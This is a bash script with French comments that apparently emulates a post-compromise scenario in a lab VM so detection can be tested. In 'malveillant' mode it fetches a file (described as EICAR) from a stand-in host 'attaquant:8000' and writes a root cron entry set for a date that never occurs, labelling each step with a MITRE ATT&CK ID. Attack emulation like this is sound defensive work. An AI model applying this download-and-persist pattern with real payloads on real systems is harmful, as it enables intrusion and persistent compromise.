#!/usr/bin/env bash
# Scénario 2, dans la VM victime, en root : l'attaquant est supposé avoir déjà une session privilégiée.
#   malveillant : télécharge EICAR et ajoute une tâche cron qui le relancerait
#   benin       : dépose un fichier texte sans danger
set -euo pipefail
MODE=${1:-malveillant}; SOURCE=${2:-http://attaquant:8000}
case $MODE in
  malveillant)
    # Traces d'un essai précédent : sans cela, un fichier identique ne serait pas signalé.
    if [ -e /srv/depot/mise-a-jour.bin ] || [ -e /etc/cron.d/mise-a-jour ]; then
      rm -f /srv/depot/mise-a-jour.bin /etc/cron.d/mise-a-jour
      sleep 5
    fi
    date '+%F %T %z  script shell, T1059.004 Unix Shell'
    curl -fsS -m 15 -o /srv/depot/mise-a-jour.bin "$SOURCE/mise-a-jour.bin"
    date '+%F %T %z  fichier téléchargé dans /srv/depot, T1105 Ingress Tool Transfer'
    # cron ne l'exécute jamais : la date choisie, le 30 février, n'existe pas.
    echo '0 0 30 2 * root /srv/depot/mise-a-jour.bin' > /etc/cron.d/mise-a-jour
    date '+%F %T %z  tâche ajoutée dans /etc/cron.d, T1053.003 Cron' ;;
  benin)
    curl -fsS -m 15 -o "/srv/depot/notes-$(date +%s).txt" "$SOURCE/notes.txt"
    date '+%F %T %z  fichier sans danger déposé dans /srv/depot' ;;
  *) echo "Usage : $0 malveillant|benin [adresse]"; exit 1 ;;
esac
